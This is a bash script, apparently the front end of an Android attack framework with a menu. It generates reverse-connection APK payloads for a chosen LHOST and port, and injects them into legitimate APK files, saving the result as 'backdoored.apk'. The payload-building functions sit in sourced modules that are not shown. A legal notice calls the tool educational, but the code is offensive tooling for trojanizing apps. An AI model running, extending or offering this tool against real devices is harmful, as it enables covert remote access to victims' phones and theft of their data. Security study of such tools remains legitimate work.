#!/bin/bash
################################################################################
# Hack-Android Framework v1.0
# Educational Android Penetration Testing Tool
#
# For authorized security testing and educational purposes only
# Usage: sudo ./hack-android.sh
################################################################################

set -e

# ============================================================================
# INITIALIZATION
# ============================================================================

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

# Create necessary directories
mkdir -p .logs output config

# Import modules
source modules/utils.sh
source modules/dependencies.sh
source modules/payloads.sh

# ============================================================================
# ROOT CHECK
# ============================================================================

if [ $EUID -ne 0 ]; then
    echo -e "${RED}This script must be run as root${RESET}"
    echo "Usage: sudo ./hack-android.sh"
    exit 1
fi

# ============================================================================
# WORKFLOW FUNCTIONS
# ============================================================================

workflow_generate_payload() {
    print_header "Generate New Payload"

    local lhost=$(get_local_ip)
    local lport="4444"
    local output_name="payload"

    # Get user inputs
    read -p "Enter LHOST [$lhost]: " -r input
    lhost="${input:-$lhost}"

    read -p "Enter LPORT [$lport]: " -r input
    lport="${input:-$lport}"

    read -p "Output filename [$output_name]: " -r input
    output_name="${input:-$output_name}"

    # Select payload
    select_payload || return 1

    # Generate
    local output_file="output/${output_name}.apk"
    generate_apk_payload "$lhost" "$lport" "$output_file" || return 1

    success "Payload ready: $output_file"
    press_enter
}

workflow_embed_payload() {
    print_header "Embed Payload in APK"

    read -p "Original APK path: " -r original_apk
    validate_apk "$original_apk" || return 1

    local lhost=$(get_local_ip)
    local lport="4444"

    read -p "LHOST [$lhost]: " -r input
    lhost="${input:-$lhost}"

    read -p "LPORT [$lport]: " -r input
    lport="${input:-$lport}"

    select_payload || return 1

    local output_file="output/backdoored.apk"
    embed_payload_in_apk "$original_apk" "$lhost" "$lport" "$output_file" || return 1

    success "Backdoored APK: $output_file"
    press_enter
}

workflow_check_status() {
    print_header "System Status"

    info "Operating System: $(lsb_release -ds 2>/dev/null || echo 'Linux')"
    info "Kernel: $(uname -r)"
    info "Local IP: $(get_local_ip)"
    info "Public IP: $(get_public_ip)"
    echo ""

    preflight_check

    press_enter
}

workflow_apk_info() {
    print_header "APK Information"

    read -p "APK file path: " -r apk_file
    get_payload_info "$apk_file"

    press_enter
}

# ============================================================================
# MAIN MENU
# ============================================================================

main_menu() {
    while true; do
        print_banner

        echo -e "${CYAN}[*] What would you like to do?${RESET}"
        echo ""
        echo "  1) Generate new APK payload"
        echo "  2) Embed payload in existing APK"
        echo "  3) View APK information"
        echo "  4) System status & check dependencies"
        echo "  5) View logs"
        echo "  6) Exit"
        echo ""
        read -p "Select [1-6]: " -r choice

        case "$choice" in
            1) workflow_generate_payload ;;
            2) workflow_embed_payload ;;
            3) workflow_apk_info ;;
            4) workflow_check_status ;;
            5) less "$LOG_FILE" ;;
            6) cleanup_and_exit ;;
            *) error "Invalid option" ;;
        esac
    done
}

cleanup_and_exit() {
    info "Cleaning up..."
    cleanup_temp
    success "Goodbye!"
    exit 0
}

# ============================================================================
# WELCOME & STARTUP
# ============================================================================

show_welcome() {
    clear
    echo -e "${CYAN}"
    cat << "EOF"
╔════════════════════════════════════════════════════════════════╗
║                  HACK-ANDROID FRAMEWORK v1.0                   ║
║            Educational Android Penetration Testing            ║
╚════════════════════════════════════════════════════════════════╝

⚠️  LEGAL NOTICE:
   This tool is for authorized security testing and educational
   purposes ONLY. Unauthorized access to computer systems is
   illegal. Always obtain written permission before testing.

   Usage of this tool on systems you do not own or have
   permission to test is ILLEGAL.

╔════════════════════════════════════════════════════════════════╗
EOF
    echo -e "${RESET}"

    if confirm "Do you understand and accept the legal terms?"; then
        info "Starting Hack-Android Framework..."
    else
        error "You must accept the terms to continue"
        exit 1
    fi
}

# ============================================================================
# STARTUP SEQUENCE
# ============================================================================

main() {
    show_welcome
    sleep 2

    # Check internet
    check_internet || warn "Some features may not work without internet"

    # Check dependencies
    if ! preflight_check; then
        error "Please fix missing dependencies and try again"
        exit 1
    fi

    # Start main menu
    main_menu
}

# ============================================================================
# ENTRY POINT
# ============================================================================

trap cleanup_and_exit EXIT
main "$@"
